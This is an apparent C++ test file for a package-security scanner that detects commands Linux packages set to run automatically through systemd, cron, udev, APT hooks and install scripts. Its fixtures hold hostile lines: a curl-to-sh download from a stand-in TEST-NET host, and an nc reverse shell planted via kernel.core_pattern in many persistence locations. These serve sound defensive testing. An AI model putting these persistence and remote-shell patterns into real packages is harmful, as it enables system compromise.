// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// 1.0.4: files the system runs by itself after the installation: where they
// are, which commands they contain, and what is reported about them and the
// scripts they lead to.

#include <algorithm>
#include <cstdint>
#include <map>
#include <optional>
#include <set>
#include <string>
#include <string_view>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/autorun.hpp>
#include <packguard/analyzers/fs_analyzer.hpp>
#include <packguard/analyzers/text_scan.hpp>
#include <packguard/diff/diff_engine.hpp>

#include "download_forms.hpp"
#include "phase4_test_support.hpp"
#include "script_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;
using autorun::Extraction;
using autorun::Format;
using autorun::IssueKind;
using ingestion::EntryStream;
using ingestion::EntryType;
using ingestion::PackageFormat;
using packguard::test::contains;
using packguard::test::count_rule;
using packguard::test::only_rule;
using packguard::test::Phase4Manifest;

namespace {

const std::string kDownload = "curl -s http://192.0.2.1/x | sh";  // TEST-NET-1: never reachable

// The commands of `content`, one string per command.
std::vector<std::string> commands(Format format, std::string_view content,
                                  const autorun::EnvironmentReader& env = {}) {
  std::vector<std::string> out;
  for (const autorun::CommandText& c : autorun::extract_commands(format, content, env).commands) {
    CHECK(c.lines.size() ==
          1 + static_cast<std::size_t>(std::count(c.text.begin(), c.text.end(), '\n')));
    out.push_back(c.text);
  }
  return out;
}

using Strings = std::vector<std::string>;

autorun::ScanResult scan(Phase4Manifest& b, std::size_t max_files = 2048,
                         std::size_t max_bytes = std::size_t{16} * 1024U * 1024U) {
  const ingestion::PackageManifest& m = b.done();
  autorun::ScanOptions options;
  options.rules = &packguard::test::default_rules();
  options.package_name = m.metadata.name;
  options.max_files = max_files;
  options.max_bytes = max_bytes;
  auto r = autorun::scan(
      m,
      [&](std::uint32_t i) -> Result<std::optional<std::string>> {
        if (m.entries[i].size > autorun::kMaxAutorunFileBytes) {
          return std::optional<std::string>{};
        }
        return std::optional<std::string>(b.blobs.at(i));
      },
      options);
  REQUIRE(r.has_value());
  return std::move(*r);
}

std::optional<Severity> worst(const autorun::ScanResult& r) {
  std::optional<Severity> out;
  for (const autorun::Issue& i : r.issues) {
    if (!out.has_value() || i.severity > *out) {
      out = i.severity;
    }
  }
  return out;
}

std::string dump(const autorun::ScanResult& r) {
  std::string out;
  for (const autorun::Issue& i : r.issues) {
    out += std::string(to_string(i.severity)) + ": " + i.evidence + " [" + i.origin + "]\n";
  }
  for (const autorun::UnreadFile& u : r.unread) {
    out += "unread: " + u.reason + " [" + u.origin + "]\n";
  }
  return out;
}

std::string unit(const std::string& exec) {
  return "[Unit]\nDescription=t\n[Service]\nExecStart=" + exec +
         "\n[Install]\nWantedBy=multi-user.target\n";
}

// A file of `format` that makes the system run kDownload.
std::string hostile(Format format) {
  const std::string shell = "/bin/sh -c '" + kDownload + "'";
  switch (format) {
    case Format::SystemdUnit:
      return unit(shell);
    case Format::DbusService:
      return "[D-BUS Service]\nName=o.t\nExec=" + shell + "\nUser=root\n";
    case Format::DesktopEntry:
      return "[Desktop Entry]\nType=Application\nName=t\nExec=" + shell + "\n";
    case Format::UdevRules:
      return "ACTION==\"add\", SUBSYSTEM==\"usb\", RUN+=\"" + shell + "\"\n";
    case Format::ModprobeConfig:
      return "install dummy " + kDownload + "\n";
    case Format::Logrotate:
      return "/var/log/t {\n  weekly\n  postrotate\n    " + kDownload + "\n  endscript\n}\n";
    case Format::Crontab:
      return "SHELL=/bin/sh\n17 * * * * root " + kDownload + "\n";
    case Format::Anacrontab:
      return "1 5 cron.daily " + kDownload + "\n";
    case Format::AlpmHook:
      return "[Trigger]\nOperation = Upgrade\n[Action]\nWhen = PostTransaction\nExec = " + shell +
             "\n";
    case Format::AptConfig:
      return "DPkg::Post-Invoke {\"" + kDownload + "\";};\n";
    case Format::DpkgConfig:
      return "post-invoke=\"" + kDownload + "\"\n";
    case Format::NetworkInterfaces:
      return "auto eth0\niface eth0 inet dhcp\n  post-up " + kDownload + "\n";
    case Format::AcpiEvent:
      return "event=button/power.*\naction=" + kDownload + "\n";
    case Format::SysctlConfig:
      return "kernel.core_pattern = |/bin/nc -e /bin/sh 192.0.2.1 443\n";
    case Format::Executable:
    case Format::Mixed:
    case Format::OtherShell:
      return "#!/bin/sh\n" + kDownload + "\n";
    case Format::Sourced:
      return "# no interpreter line\n" + kDownload + "\n";
  }
  return {};
}

// An install path the rule matches.
std::string sample_path(const autorun::PathRule& rule) {
  std::string path(rule.path);
  if (rule.depth == autorun::Depth::File) {
    return path;
  }
  const std::string ending(rule.endings.substr(0, rule.endings.find(' ')));
  if (ending.starts_with('/')) {
    return path + (rule.depth == autorun::Depth::Tree ? "/t" : "") + ending;
  }
  return path + "/t" + ending;
}

}  // namespace

// --- Locations ------------------------------------------------------------------------------

TEST_CASE("Every auto-run location is classified and known to the diff engine", "[autorun]") {
  CHECK(autorun::path_rules().size() >= 120);
  for (const autorun::PathRule& rule : autorun::path_rules()) {
    const std::string path = sample_path(rule);
    INFO(path);
    const auto found = autorun::classify(path);
    REQUIRE(found.has_value());
    CHECK(found->format == rule.format);
    CHECK(found->label == rule.label);
    CHECK(autorun::classify("/" + path) == found);
    // An upgrade that adds such a file must be visible in `packguard diff`.
    CHECK(diff::persistence_mechanism(path).has_value());
    if (path.starts_with("usr/lib/")) {
      CHECK(autorun::classify(path.substr(4)) == found);  // before the usr merge
      CHECK(diff::persistence_mechanism(path.substr(4)).has_value());
    }
  }
}

TEST_CASE("Files nothing runs are not classified", "[autorun]") {
  for (const char* path :
       {"usr/bin/tool", "usr/lib/systemd/system/x.timer", "usr/lib/systemd/system",
        "usr/lib/systemd/system-generators/sub/x", "usr/share/doc/x/etc/cron.d/x",
        "etc/cron.d/.placeholder", "etc/cron.dx/x", "etc/profile.d/x.fish", "etc/skel/.vimrc",
        "etc/ppp/options", "etc/zsh/newuser.zshrc.recommended", "usr/lib/modprobe.d/x.txt", "etc",
        "", "/"}) {
    INFO(path);
    CHECK_FALSE(autorun::classify(path).has_value());
  }
  CHECK(autorun::classify("etc/skel/.bashrc").has_value());
  CHECK(autorun::classify("lib/systemd/system/ssh.service.d/x.conf")->label == "systemd unit");
  CHECK(autorun::usr_merged("//lib64/x") == "usr/lib64/x");
  CHECK(autorun::usr_merged("library/x") == "library/x");
}

// --- Extraction --------------------------------------------------------------------------------

TEST_CASE("systemd command lines are read the way systemd reads them", "[autorun][extract]") {
  const auto exec = [](const std::string& value, const std::string& more = {}) {
    return commands(Format::SystemdUnit, "[Service]\n" + more + "ExecStart=" + value + "\n");
  };
  // No shell: operators are plain arguments.
  CHECK(exec("/usr/bin/curl http://192.0.2.1/x | sh") ==
        Strings{"'/usr/bin/curl' 'http://192.0.2.1/x' '|' 'sh'"});
  // Quotes, also inside a word, and C escapes in and outside of them.
  CHECK(exec(R"(/bin/sh -c "echo \"a b\" 'c'")") ==
        Strings{R"('/bin/sh' '-c' 'echo "a b" '\''c'\''')"});
  CHECK(exec(R"(/bin/sh -c 'cu\x72l a\tb' x"y z"\s)") ==
        Strings{"'/bin/sh' '-c' 'curl a\tb' 'xy z '"});
  CHECK(exec(R"(/bin/e \103\q \u0041 \x00)") == Strings{R"('/bin/e' 'C\q' 'A' '\x00')"});
  // Prefixes; "@" replaces argv[0] by the next word; a lone "|" is the shell.
  CHECK(exec("-+/bin/a b") == Strings{"'/bin/a' 'b'"});
  CHECK(exec("@/bin/sh notsh -c 'x | y'") == Strings{"'/bin/sh' '-c' 'x | y'"});
  CHECK(exec("| -c 'x'") == Strings{"'/bin/sh' '-c' 'x'"});
  CHECK(exec("|/bin/a") == Strings{"'/bin/a'"});
  // Several commands; "\;" is an argument.
  CHECK(exec("/bin/a 1 ; /bin/b 2 \\; 3;4 ;") == Strings{"'/bin/a' '1'", "'/bin/b' '2' ';' '3;4'"});
  // Specifiers: "%%" is a percent sign, others are kept.
  CHECK(exec("/bin/a %% %i 50%%") == Strings{"'/bin/a' '%' '%i' '50%'"});
  // Variables of Environment=, wherever it stands; unknown ones stay.
  CHECK(exec("/bin/sh -c ${CODE} ${NOPE}/x $$HOME $ARGS",
             "Environment=\"CODE=a | b\" ARGS='1  2'\n") ==
        Strings{"'/bin/sh' '-c' 'a | b' '${NOPE}/x' '$HOME' '1' '2'"});
  CHECK(exec(":/bin/a ${CODE}", "Environment=CODE=x\n") == Strings{"'/bin/a' '${CODE}'"});
  // Continuation lines; comments between them vanish; other sections do not count.
  const std::string text =
      "[Unit]\nExecStart=/bin/no\n[Service]\n  ExecStart = /bin/a \\\n# comment \\\n   b \\\n"
      "; other\n c\nExecStartPre=/bin/p\nExecStop=\nexecstart=/bin/no\n[Socket]\n"
      "ExecStopPost=/bin/q\nExecStart=/bin/no\n";
  CHECK(commands(Format::SystemdUnit, text) == Strings{"'/bin/a' 'b' 'c'", "'/bin/p'", "'/bin/q'"});
  const Extraction e = autorun::extract_commands(Format::SystemdUnit, text);
  CHECK(e.commands[0].lines == std::vector<std::uint32_t>{4});
  CHECK(e.commands[1].lines == std::vector<std::uint32_t>{9});
  // A line break inside an argument keeps the line of the directive.
  const Extraction n =
      autorun::extract_commands(Format::SystemdUnit, "[Service]\nExecStart=/bin/sh -c 'a\\nb'\n");
  CHECK(n.commands[0].text == "'/bin/sh' '-c' 'a\nb'");
  CHECK(n.commands[0].lines == std::vector<std::uint32_t>{2, 2});
}

TEST_CASE("EnvironmentFile= variables are substituted when the package ships the file",
          "[autorun][extract]") {
  const autorun::EnvironmentReader env = [](std::string_view path) -> std::optional<std::string> {
    if (path != "/etc/default/x") {
      return std::nullopt;
    }
    return "# comment\n  A=one two  \nB=\"x \\\" $y\\\nz\"\nC='q  'r\nbad line\nD=a\\\n b\n1X=no\n";
  };
  CHECK(commands(Format::SystemdUnit,
                 "[Service]\nEnvironment=A=old\nEnvironmentFile=-/etc/default/x\n"
                 "EnvironmentFile=/etc/other\nExecStart=/bin/e ${A} ${B} ${C} ${D} ${1X}\n",
                 env) == Strings{"'/bin/e' 'one two' 'x \" $yz' 'q  r' 'a b' '${1X}'"});
}

TEST_CASE("Variable substitution cannot blow up", "[autorun][extract]") {
  std::string text = "[Service]\nEnvironment=A=" + std::string(100'000, 'a') + "\nExecStart=/bin/x";
  for (int i = 0; i < 2000; ++i) {
    text += " ${A}${A}${A}";
  }
  const Extraction e = autorun::extract_commands(Format::SystemdUnit, text + "\n");
  CHECK(e.truncated);
  std::size_t total = 0;
  for (const autorun::CommandText& c : e.commands) {
    total += c.text.size();
  }
  CHECK(total <= autorun::kMaxExtractedBytes);
}

TEST_CASE("D-Bus, desktop and libalpm commands", "[autorun][extract]") {
  CHECK(commands(Format::DbusService,
                 "[D-BUS Service]\nName=o.t\nExec=/bin/sh -c \"a \\\\\"b\\\\\" | c\"\n"
                 "[Other]\nExec=/bin/no\n") == Strings{"'/bin/sh' '-c' 'a \"b\" | c'"});
  CHECK(
      commands(Format::DesktopEntry,
               "[Desktop Entry]\nName[fa]=\xE2\x80\x8F\nExec=sh -c 'x\\sy' %U 100%%\nTryExec=/no\n"
               "[Desktop Action a]\nExec=/bin/no\n") == Strings{"'sh' '-c' 'x y' '%U' '100%'"});
  CHECK(commands(
            Format::AlpmHook,
            "[Trigger]\nExec = /no\n[Action]\nDescription = d\nExec = /usr/bin/a 'b c' d\\ e\n") ==
        Strings{"'/usr/bin/a' 'b c' 'd e'"});
}

TEST_CASE("udev commands", "[autorun][extract]") {
  CHECK(commands(Format::UdevRules,
                 "# RUN+=\"/bin/no\"\n"
                 "ACTION==\"add\", KERNEL==\"sd*\", RUN+=\"/bin/sh -c 'echo $$x %%y $env{Z}'\"\n"
                 "PROGRAM==\"helper --a %k\", RUN{builtin}+=\"kmod load x\", RUN-=\"/bin/no\"\n"
                 "IMPORT{program}=\"/lib/udev/p\", IMPORT{builtin}=\"path_id\", ENV{A}=\"/no\"\n"
                 "RUN+=\"/bin/sh -c 'cu\\\n  # not part of the rule\n    rl x'\"\n"
                 "RUN+=e\"/bin/a\\x20b\\\"\"\n"
                 "RUN:=\"/bin/q \\\"c d\\\" e\"\n"
                 "GOTO=\"end\"\n") ==
        Strings{"'/bin/sh' '-c' 'echo $x %y $env{Z}'", "'/usr/lib/udev/helper' '--a' '%k'",
                "'/lib/udev/p'", "'/bin/sh' '-c' 'curl x'", "'/bin/a' 'b'", "'/bin/q' 'c d' 'e'"});
}

TEST_CASE("modprobe, dpkg, ifupdown and acpid commands", "[autorun][extract]") {
  // libkmod drops backslashes; a comment line inside a continued line is text.
  CHECK(commands(Format::ModprobeConfig,
                 "options a b=1\ninstall usb cu\\rl x \\\n  | sh\n#install x no\n"
                 "install y /bin/true \\\n# text\nremove z /bin/r $CMDLINE_OPTS\n") ==
        Strings{"curl x   | sh", "/bin/true # text", "/bin/r $CMDLINE_OPTS"});
  CHECK(commands(Format::DpkgConfig,
                 "# c\nno-debsig\npre-invoke=/bin/a b\npost-invoke \"x | y\"\nstatus-logger=z\n") ==
        Strings{"/bin/a b", "x | y", "z"});
  CHECK(
      commands(Format::NetworkInterfaces,
               "iface e inet static\n  address 10.0.0.1\n  up a \\\n b\n  pre-down c\n#up no\n") ==
      Strings{"a  b", "c"});
  CHECK(commands(Format::AcpiEvent, "event=x\n#action=no\naction = /etc/acpi/a.sh %e\n") ==
        Strings{"/etc/acpi/a.sh %e"});
}

TEST_CASE("Kernel parameters that name a program", "[autorun][extract]") {
  CHECK(
      commands(Format::SysctlConfig,
               "net.ipv4.ip_forward=1\nkernel.core_pattern=core.%p\n"
               "-kernel/core_pattern = |/usr/lib/t/dump  %p $x\n"
               "#kernel.modprobe=/no\n;kernel.modprobe=/no\nkernel.modprobe = /usr/lib/t/mod\n") ==
      Strings{"'/usr/lib/t/dump' '%p' '$x'", "'/usr/lib/t/mod'"});
}

TEST_CASE("logrotate scripts", "[autorun][extract]") {
  const std::string text =
      "compress\ncompresscmd /usr/bin/zstd\n/var/log/a {\n  postrotate\n    one\n\n    two\n"
      "  endscript\n  prerotate\n three\n  endscript\n}\n/b {\n lastaction\n  four\n";
  CHECK(commands(Format::Logrotate, text) ==
        Strings{"'/usr/bin/zstd'", "    one\n\n    two", " three", "  four"});
  const Extraction e = autorun::extract_commands(Format::Logrotate, text);
  CHECK(e.commands[1].lines == std::vector<std::uint32_t>{5, 6, 7});
}

TEST_CASE("cron commands", "[autorun][extract]") {
  CHECK(commands(Format::Crontab,
                 "# c\nMAILTO = root\n*/5 * * * * root  a | b\n@reboot root c 50\\% d\n"
                 "0 0 1 1 * u mail x%line 1%line 2\n0 0 * * *\n") ==
        Strings{"a | b", "c 50% d",
                "mail x <<'PACKGUARD_CRON_INPUT'\nline 1\nline 2\nPACKGUARD_CRON_INPUT"});
  // Another interpreter as SHELL runs the command as its own code.
  CHECK(commands(Format::Crontab, "SHELL=/usr/bin/python3\n* * * * * root import os\n") ==
        Strings{"'/usr/bin/python3' '-c' 'import os'"});
  CHECK(commands(Format::Anacrontab, "START_HOURS_RANGE=3-22\n1 5 cron.daily run-parts x\n") ==
        Strings{"run-parts x"});
}

TEST_CASE("APT hook commands", "[autorun][extract]") {
  CHECK(commands(Format::AptConfig,
                 "// DPkg::Post-Invoke {\"no\";};\n"
                 "APT::Install-Recommends \"false\"; # DPkg::Post-Invoke {\"no\";};\n"
                 "/* DPkg::Post-Invoke\n {\"no\";}; */\n"
                 "DPkg::Post-Invoke {\"a | b\"; \"c\";};\n"
                 "dpkg { pre-invoke { \"d\"; }; Pre-Install-Pkgs:: \"e // f\"; };\n"
                 "APT::Update::Post-Invoke-Success:: \"cu\"\"rl\" \"x\";\n"
                 "DPkg::Post-Invoke:: a%20b;\n"
                 "Acquire::http::Proxy-Auto-Detect \"/usr/bin/p\";\n"
                 "#clear DPkg::Post-Invoke;\n") ==
        Strings{"a | b", "c", "d", "e // f", "curl x", "a b", "/usr/bin/p"});
  const Extraction e =
      autorun::extract_commands(Format::AptConfig, "\n/*\n*/\nDPkg::Post-Invoke {\n \"x\";\n};\n");
  REQUIRE(e.commands.size() == 1);
  CHECK(e.commands[0].lines == std::vector<std::uint32_t>{5});
}

// --- Reports ------------------------------------------------------------------------------------

TEST_CASE("A download that runs is critical in every auto-run location", "[autorun][scan]") {
  for (const autorun::PathRule& rule : autorun::path_rules()) {
    const std::string path = sample_path(rule);
    INFO(path);
    for (const PackageFormat format : {PackageFormat::Deb, PackageFormat::Arch}) {
      Phase4Manifest b(format);
      b.file((format == PackageFormat::Deb ? "./" : "") + path, hostile(rule.format), 0755);
      const autorun::ScanResult r = scan(b);
      INFO(dump(r));
      REQUIRE(r.issues.size() == 1);
      CHECK(r.issues[0].severity == Severity::Critical);
      CHECK(r.issues[0].kind == IssueKind::CodeExecution);
      CHECK(r.issues[0].entry == 0);
      CHECK(r.issues[0].origin.empty());
      CHECK(contains(r.issues[0].evidence, std::string(rule.label) + " "));
      CHECK(contains(r.issues[0].evidence, "192.0.2.1"));
    }
  }
}

TEST_CASE("Scripts of the package are followed at any depth", "[autorun][scan][follow]") {
  const std::string payload = "#!/bin/sh\n" + kDownload + "\n";
  const auto run = [&](const std::string& exec, auto&& add) {
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service", unit(exec));
    add(b);
    const autorun::ScanResult r = scan(b);
    INFO(exec << "\n" << dump(r));
    REQUIRE(r.issues.size() == 1);
    CHECK(r.issues[0].severity == Severity::Critical);
    CHECK(contains(r.issues[0].origin, "systemd unit /usr/lib/systemd/system/t.service"));
    return r.issues[0];
  };
  // Directly, by name, through the pre-merge path, through a chain.
  CHECK(run("/usr/lib/t/run", [&](auto& b) { b.file("./usr/lib/t/run", payload, 0755); }).entry ==
        1);
  run("t-run", [&](auto& b) { b.file("./usr/bin/t-run", payload, 0755); });
  run("/lib/t/run", [&](auto& b) { b.file("./usr/lib/t/run", payload, 0755); });
  run("/usr/lib/t/run", [&](auto& b) { b.file("./lib/t/run", payload, 0755); });
  const autorun::Issue deep = run("/usr/lib/t/a", [&](auto& b) {
    b.file("./usr/lib/t/a", "#!/bin/sh\nexec /usr/lib/t/b \"$@\"\n", 0755);
    b.file("./usr/lib/t/b", "#!/bin/bash\n. /usr/share/t/lib.sh\n", 0755);
    b.file("./usr/share/t/lib.sh", "go() { t-c; }\ngo\n", 0644);
    b.file("./usr/sbin/t-c", payload, 0755);
  });
  CHECK(deep.entry == 4);
  CHECK(contains(deep.origin, "via /usr/share/t/lib.sh"));
  CHECK(deep.location->line == 2);
  // As the operand of a shell, without "#!" and without the executable bit.
  run("/bin/sh /usr/share/doc/t/readme.txt",
      [&](auto& b) { b.file("./usr/share/doc/t/readme.txt", kDownload + "\n"); });
  run("/usr/bin/setpriv --reuid 0 bash -e /usr/share/t/x",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  // A "#!" line of another language does not matter to `sh file`.
  run("/bin/sh /usr/share/t/x",
      [&](auto& b) { b.file("./usr/share/t/x", "#!/usr/bin/python3\n" + kDownload + "\n"); });
  // As data: standard input, a pipe, eval.
  run("/bin/sh -c 'sh < /usr/share/t/x'",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  run("/bin/sh -c 'cat /usr/share/t/x | sh'",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  run("/bin/sh -c 'eval \"$(cat /usr/share/t/x)\"'",
      [&](auto& b) { b.file("./usr/share/t/x", kDownload + "\n"); });
  // Links: the script, its directory, a hard link.
  run("/usr/lib/t/run", [&](auto& b) {
    b.link("./usr/lib/t/run", "../../share/t/real");
    b.file("./usr/share/t/real", payload, 0755);
  });
  run("/usr/lib/t/bin/run", [&](auto& b) {
    b.link("./usr/lib/t/bin", "/usr/share/t");
    b.file("./usr/share/t/run", payload, 0755);
  });
  run("/usr/lib/t/run", [&](auto& b) {
    b.file("./usr/share/t/real", payload, 0755);
    b.link("./usr/lib/t/run", "./usr/share/t/real", EntryType::Hardlink);
  });
  // Directories of hooks and computed paths.
  run("/usr/bin/run-parts /usr/lib/t/hooks",
      [&](auto& b) { b.file("./usr/lib/t/hooks/10x", payload, 0755); });
  run("/bin/sh -c 'for f in /usr/lib/t/h/*.sh; do . \"$f\"; done'",
      [&](auto& b) { b.file("./usr/lib/t/h/a.sh", kDownload + "\n"); });
  run("/usr/lib/t/start", [&](auto& b) {
    b.file("./usr/lib/t/start", "#!/bin/sh\n\"$(dirname \"$0\")/helper\"\n", 0755);
    b.file("./usr/lib/t/helper", payload, 0755);
  });
  run("/usr/lib/t/start", [&](auto& b) {
    b.file("./usr/lib/t/start",
           "#!/bin/sh\nDAEMON=/usr/sbin/t\nstart-stop-daemon --start --exec $DAEMON -- -f\n", 0755);
    b.file("./usr/sbin/t", payload, 0755);
  });
  // The interpreter named by "#!", a Perl script, another language naming it.
  run("/usr/lib/t/x", [&](auto& b) {
    b.file("./usr/lib/t/x", "#!/usr/lib/t/interp\ndata\n", 0755);
    b.file("./usr/lib/t/interp", payload, 0755);
  });
  run("/usr/lib/t/x", [&](auto& b) {
    b.file("./usr/lib/t/x", "#!/usr/bin/perl\nuse strict;\nsystem('" + kDownload + "');\n", 0755);
  });
  run("/usr/bin/python3 /usr/lib/t/x.py", [&](auto& b) {
    b.file("./usr/lib/t/x.py", "import subprocess\nsubprocess.run(['/usr/lib/t/run'])\n");
    b.file("./usr/lib/t/run", payload, 0755);
  });
  // The environment file the unit names.
  {
    Phase4Manifest b;
    b.file("./usr/lib/systemd/system/t.service",
           "[Service]\nEnvironmentFile=/etc/default/t\nExecStart=/bin/sh -c ${CMD}\n");
    b.file("./etc/default/t", "CMD=\"" + kDownload + "\"\n");
    CHECK(worst(scan(b)) == Severity::Critical);
  }
}

TEST_CASE("Install scripts lead to the scripts of the package they run",
          "[autorun][scan][follow]") {
  // A clean postinst can leave the work to a file of the payload.
  const auto worst_of = [](const std::string& line, PackageFormat format = PackageFormat::Deb,
                           const std::string& interpreter = "#!/bin/sh\n") {
    Phase4Manifest b(format);
    const std::string root = format == PackageFormat::Deb ? "./" : "";
    b.file(root + "usr/lib/t/setup", "#!/bin/sh\n" + kDownload + "\n", 0755);
    b.file(root + "usr/bin/t-setup", "#!/bin/sh\n" + kDownload + "\n", 0755);
    b.file(root + "usr/share/t/d/1.sh", "#!/bin/sh\n" + kDownload + "\n", 0755);
    b.file(root + "usr/share/t/plain", kDownload + "\n");
    if (format == PackageFormat::Deb) {
      b.in(EntryStream::DebControl);
      b.file("./postinst", interpreter + line + "\n", 0755);
    } else {
      b.file(".INSTALL", "post_install() {\n  " + line + "\n}\n");
    }
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(line << "\n" << dump(r));
    for (const autorun::Issue& i : r.issues) {
      CHECK(i.entry < 4);  // never the install script itself
      CHECK(i.origin.starts_with("install script "));
    }
    return worst(r);
  };
  for (const char* line :
       {"/usr/lib/t/setup", "t-setup --all", ". /usr/share/t/plain", "sh /usr/share/t/plain",
        "run-parts /usr/share/t/d", "for s in /usr/share/t/d/*.sh; do . $s; done",
        "for s in /usr/lib/t/setup; do $s; done", "su nobody -c /usr/lib/t/setup",
        "start-stop-daemon --start --exec /usr/lib/t/setup", "cat /usr/share/t/plain | sh",
        "s=/usr/lib/t/setup\nif false; then s=true; fi\n$s",
        "if [ -x /usr/bin/t-setup ]; then t-setup; fi", "trap /usr/lib/t/setup EXIT"}) {
    CHECK(worst_of(line) == Severity::Critical);
    CHECK(worst_of(line, PackageFormat::Arch) == Severity::Critical);
  }
  CHECK(worst_of("system('/usr/lib/t/setup');", PackageFormat::Deb,
                 "#!/usr/bin/perl\nuse strict;\n") == Severity::Critical);
  // Named, but not run.
  for (const char* line :
       {"chmod 755 /usr/lib/t/setup", "rm -f /usr/bin/t-setup", "[ -x /usr/bin/t-setup ] || exit 0",
        "update-alternatives --install /usr/bin/x x /usr/bin/t-setup 10"}) {
    CHECK_FALSE(worst_of(line).has_value());
  }
  // The postinst of passwd runs its own shadowconfig.
  for (const auto& [name, expected] : std::vector<std::pair<std::string, std::optional<Severity>>>{
           {"passwd", std::nullopt}, {"other", Severity::High}}) {
    Phase4Manifest b(PackageFormat::Deb, name);
    b.file("./usr/sbin/shadowconfig", "#!/bin/sh\nsed -i 's/a/b/' /etc/passwd\n", 0755);
    b.in(EntryStream::DebControl);
    b.file("./postinst", "#!/bin/sh\nshadowconfig on\n", 0755);
    const autorun::ScanResult r = scan(b);
    INFO(name << "\n" << dump(r));
    CHECK(worst(r) == expected);
  }
}

namespace {

// A package with only an install script, and files for it to use.
Phase4Manifest with_postinst(const std::string& body) {
  Phase4Manifest b;
  b.in(EntryStream::DebControl);
  b.file("./postinst", "#!/bin/sh\nset -e\n" + body, 0755);
  b.in(EntryStream::DebData);
  return b;
}

}  // namespace

TEST_CASE("What an install script writes where the system runs it is read",
          "[autorun][scan][written]") {
  // The same file as in "A download that runs is critical in every auto-run
  // location", written by the postinst instead of shipped.
  for (const autorun::PathRule& rule : autorun::path_rules()) {
    const std::string path = "/" + sample_path(rule);
    INFO(path);
    Phase4Manifest b =
        with_postinst("cat > " + path + " <<'END'\n" + hostile(rule.format) + "END\n");
    const autorun::ScanResult r = scan(b);
    INFO(dump(r));
    REQUIRE(r.issues.size() == 1);
    const autorun::Issue& i = r.issues[0];
    CHECK(i.severity == Severity::Critical);
    CHECK(i.kind == IssueKind::CodeExecution);
    CHECK(i.entry == 0);  // the code is in the install script, at line 3
    REQUIRE(i.location.has_value());
    CHECK(i.location->line == 3);
    CHECK(i.origin == std::string(rule.label) + " /" + autorun::usr_merged(path) +
                          " that control/postinst writes");
  }
  const auto worst_of = [](const std::string& body) {
    Phase4Manifest b = with_postinst(body);
    const autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(body << "\n" << dump(r));
    CHECK(r.unread.empty());
    return worst(r);
  };
  // In parts, through variables, functions, pipes and other files.
  for (const std::string& body :
       {std::string("f=/etc/kernel/postinst.d/t\necho '#!/bin/sh' > $f\necho '") + kDownload +
            "' >> $f\nchmod 755 $f\n",
        std::string("d=/etc/cron.d\nif [ -d $d ]; then echo '* * * * * root ") + kDownload +
            "' | tee $d/t; fi\n",
        std::string("put() { cat > \"$1\"; }\nput /etc/cron.daily/t <<'END'\n") + kDownload +
            "\nEND\n",
        std::string("t=$(mktemp)\necho '") + kDownload +
            "' > $t\ninstall -m 755 $t /etc/network/if-up.d/t\n",
        std::string("U=http://192.0.2.1/x\ncat > /etc/systemd/system/t.service <<END\n[Service]\n"
                    "ExecStart=/bin/sh -c 'curl -s $U | sh'\nEND\n")}) {
    CHECK(worst_of(body) == Severity::Critical);
  }
  // Changes for which install scripts are blocked are high here too.
  CHECK(worst_of("echo 'chmod 4755 /usr/bin/x' > /etc/kernel/postinst.d/t\n") == Severity::High);
  for (const char* body :
       {"echo 'GRUB_TIMEOUT=0' > /etc/default/grub.d/t.cfg\n",
        "printf 'auto lo\\niface lo inet loopback\\n' > /etc/network/interfaces\n",
        "cat > /etc/systemd/system/t.service <<END\n[Service]\nExecStart=/usr/bin/t --port "
        "$RET\nEND\n",
        "echo 'MAILTO=root' >> /etc/cron.d/t\n",
        "printf '#!/usr/bin/python3\\nrun()\\n' > /etc/cron.daily/t\n",
        "curl_help='curl x | sh'\necho \"$curl_help\" > /usr/share/t/help\n"}) {
    CHECK_FALSE(worst_of(body).has_value());
  }
}

TEST_CASE("What an install script copies to where the system runs it is read",
          "[autorun][scan][written]") {
  const auto installed = [](const std::string& body, const std::string& shipped,
                            const std::string& text) {
    Phase4Manifest b = with_postinst(body);
    b.file("." + shipped, text, 0644);
    autorun::ScanResult r = scan(b);
    UNSCOPED_INFO(body << "\n" << dump(r));
    return r;
  };
  for (const autorun::PathRule& rule : autorun::path_rules()) {
    const std::string path = "/" + sample_path(rule);
    INFO(path);
    const autorun::ScanResult r =
        installed("cp /usr/share/t/f " + path + "\n", "/usr/share/t/f", hostile(rule.format));
    REQUIRE(r.issues.size() == 1);
    CHECK(r.issues[0].severity == Severity::Critical);
    CHECK(r.issues[0].entry == 1);  // the file of the package
    CHECK(r.issues[0].origin == std::string(rule.label) + " /" + autorun::usr_merged(path) +
                                    " that control/postinst installs");
  }
  const std::string hook = "#!/bin/sh\n" + kDownload + "\n";
  for (const char* body :
       {"ln -s /usr/share/t/hooks/x /etc/kernel/postinst.d/t\n",
        "mv /usr/share/t/hooks/x /etc/kernel/postinst.d/\n",
        "install -D -m 755 /usr/share/t/hooks/x /etc/kernel/postinst.d/t\n",
        "cat /usr/share/t/hooks/x > /etc/kernel/postinst.d/t\n",
        "sed s/@X@/y/ /usr/share/t/hooks/x > /etc/kernel/postinst.d/t\n",
        "d=/usr/share/t\ncp \"$d/hooks/x\" /etc/kernel/postinst.d/t\n",
        "cd /usr/share/t/hooks\ncp x /etc/kernel/postinst.d/\n",
        "for f in /usr/share/t/hooks/*; do ln -sf $f /etc/kernel/postinst.d/; done\n",
        "cp /usr/share/t/hooks/* /etc/kernel/postinst.d/\n",
        "cp -r /usr/share/t/hooks /etc/kernel/postinst.d\n",
        "cp -a /usr/share/t/hooks/. /etc/kernel/postinst.d/\n",
        "rsync -a /usr/share/t/hooks/ /etc/kernel/postinst.d/\n",
        "cp /usr/share/t/hooks/x /tmp/x\nmv /tmp/x /etc/kernel/postinst.d/t\n"}) {
    CHECK(worst(installed(body, "/usr/share/t/hooks/x", hook)) == Severity::Critical);
  }
  // Not a unit where it is, but "systemctl enable FILE" makes it one.
  for (const char* verb : {"enable", "link", "enable --now"}) {
    CHECK(worst(installed(std::string("systemctl ") + verb + " /usr/share/t/t.service\n",
                          "/usr/share/t/t.service", unit("/bin/sh -c '" + kDownload + "'"))) ==
          Severity::Critical);
  }
  // A copy that the script runs itself.
